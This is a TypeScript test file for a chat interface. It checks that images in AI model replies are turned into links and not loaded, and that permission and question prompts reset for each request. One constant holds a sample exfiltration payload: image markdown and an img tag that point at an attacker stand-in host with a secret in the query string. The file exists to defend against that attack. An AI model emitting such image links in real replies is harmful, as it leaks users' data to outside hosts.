/** Model output never loads a remote image, and a new permission or question starts unanswered. */
import { describe, expect, test } from 'bun:test'
import { createElement, isValidElement, type ReactNode } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { ActivityFeed } from '../src/components/ActivityFeed'
import { MessageBubble } from '../src/components/MessageBubble'
import { PermissionBlock } from '../src/components/PermissionBlock'
import { QuestionBlock } from '../src/components/QuestionBlock'
import type { ActivityState } from '../src/hooks/useActivity'

const EVIL = 'look ![chart](https://evil.example/p.png?q=secret) ![][ref] <img src="https://evil.example/raw.png">\n\n[ref]: https://evil.example/ref.png'
const PIXEL = 'data:image/png;base64,iVBORw0KGgo='
const activity = (o: Partial<ActivityState>): ActivityState => ({
  status: 'writing', thinkingText: '', streamingText: '', toolCalls: [], pendingPermission: null, pendingQuestion: null, agentLogs: [], ...o,
})
const noop = () => {}
const feed = (a: ActivityState) => ({ activity: a, onPermissionRespond: noop, onQuestionRespond: noop })
const bubble = (content: string, role = 'assistant') =>
  renderToStaticMarkup(createElement(MessageBubble, { message: { id: '1', session_id: 's', role, content, created_at: '2026-12-24T00:00:00Z' } as any }))

describe('images in model output', () => {
  test('a finished reply links to a remote image instead of loading it', () => {
    const h = bubble(EVIL)
    expect(h).not.toContain('<img')
    expect(h).toContain('href="https://evil.example/p.png?q=secret"')
    expect(h).toContain('>chart</a>')
  })
  test('so does a reply that is still streaming', () => {
    const h = renderToStaticMarkup(createElement(ActivityFeed, feed(activity({ streamingText: EVIL }))))
    expect(h).not.toContain('<img')
    expect(h).toContain('>chart</a>')
  })
  test('an attached data: image still shows', () => {
    expect(bubble(`![](${PIXEL})\nhi`, 'user')).toContain(`<img src="${PIXEL}"`)
  })
  test('links open in a new tab without the opener', () => {
    expect(bubble('[x](https://a.example)')).toContain('target="_blank" rel="noopener noreferrer"')
  })
})

function find(node: ReactNode, type: unknown): any {
  if (Array.isArray(node)) return node.map((n) => find(n, type)).find(Boolean)
  if (!isValidElement(node)) return undefined
  return node.type === type ? node : find((node.props as any).children, type)
}

test('permission and question blocks are keyed by request, so answered state cannot carry over', () => {
  const tree = (id: string) =>
    ActivityFeed(feed(activity({
      pendingPermission: { request_id: id, tool_name: 'Bash', tool_input: {} },
      pendingQuestion: { request_id: id, question: 'q' },
    })))
  for (const block of [PermissionBlock, QuestionBlock]) {
    expect(find(tree('r1'), block).key).toBe('r1')
    expect(find(tree('r2'), block).key).toBe('r2')
  }
})
